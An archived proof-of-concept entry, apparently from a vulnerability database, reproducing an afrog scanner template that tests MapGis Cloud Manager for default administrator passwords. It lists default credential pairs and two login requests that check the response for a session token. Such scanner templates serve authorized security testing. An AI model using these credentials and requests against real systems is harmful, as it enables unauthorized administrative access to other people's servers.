---
title: 'mapgis-cloud-manager-default-password: MapGis Cloud Manager Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MapGis Cloud Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/mapgis-cloud-manager-default-password.yaml
biupoc_url: https://poc.biu.life/ti/3VYvd5rzkCMWJOruXkCJXttZiCh8-OcKxQbH44-nTHux6zsJ5RihaXiYNBe3mF22syeA5AGNppCkNvXozpj1qpI4TcMSZ6CKmGBue_kbsPQGXw6u
references:
- http://www.smaryun.com/help/latest/MapGISIGServer/operation/%E5%AE%89%E5%85%A8/%E5%AE%89%E5%85%A8%E9%85%8D%E7%BD%AE.html
- http://www.smaryun.com/help/latest/MapGISUE/operation/UE.html
- http://www.smaryun.com/help/latest/MapGISIGServer/installation/install/KeyAuthorization.html
- https://mkp-res.hc-cdn.com/marketplace/public/app/attachment/20220401/ef6de74b-3461-4b90-b5a2-63b9a835d1cc/2204010310202869.pdf
---

# mapgis-cloud-manager-default-password: MapGis Cloud Manager Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3VYvd5rzkCMWJOruXkCJXttZiCh8-OcKxQbH44-nTHux6zsJ5RihaXiYNBe3mF22syeA5AGNppCkNvXozpj1qpI4TcMSZ6CKmGBue_kbsPQGXw6u) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MapGis Cloud Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

deafult info: admin / sa admin / sa.mapgis zondy / sa.mapgis

## PoC

```yaml
id: mapgis-cloud-manager-default-password

info:
  name: MapGis Cloud Manager Default Password
  author: zan8in
  severity: high
  verified: true
  description: |-
    deafult info: admin / sa    admin / sa.mapgis    zondy / sa.mapgis
  tags: mapgis,cloud,manager,default-password
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /manager/user/login
      body: username=admin&password=MZYZFc8xsG3D4BsrNFyA1rycKm7C7PUwzxItAbdFu7gJ%3DE%3DN&code=
    expression: response.status == 200 && response.body.bcontains(b'"msg":') && response.body.bcontains(b'"code":') && response.body.bcontains(b'"token":')
  r1:
    request:
      method: POST
      path: /manager/user/login
      body: username=admin&password=m7RGgJbDfayRHRxFEyqNXAPYwhN3afhiysBkfPsyMtQt=D=C
    expression: response.status == 200 && response.body.bcontains(b'"msg":') && response.body.bcontains(b'"code":') && response.body.bcontains(b'"token":')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_mapgis-cloud-manager-default-password-mapgis-cloud-manager-default-password.yaml`](../../pocs/2025/2025_mapgis-cloud-manager-default-password-mapgis-cloud-manager-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/mapgis-cloud-manager-default-password.yaml
- http://www.smaryun.com/help/latest/MapGISIGServer/operation/%E5%AE%89%E5%85%A8/%E5%AE%89%E5%85%A8%E9%85%8D%E7%BD%AE.html
- http://www.smaryun.com/help/latest/MapGISUE/operation/UE.html
- http://www.smaryun.com/help/latest/MapGISIGServer/installation/install/KeyAuthorization.html
- https://mkp-res.hc-cdn.com/marketplace/public/app/attachment/20220401/ef6de74b-3461-4b90-b5a2-63b9a835d1cc/2204010310202869.pdf
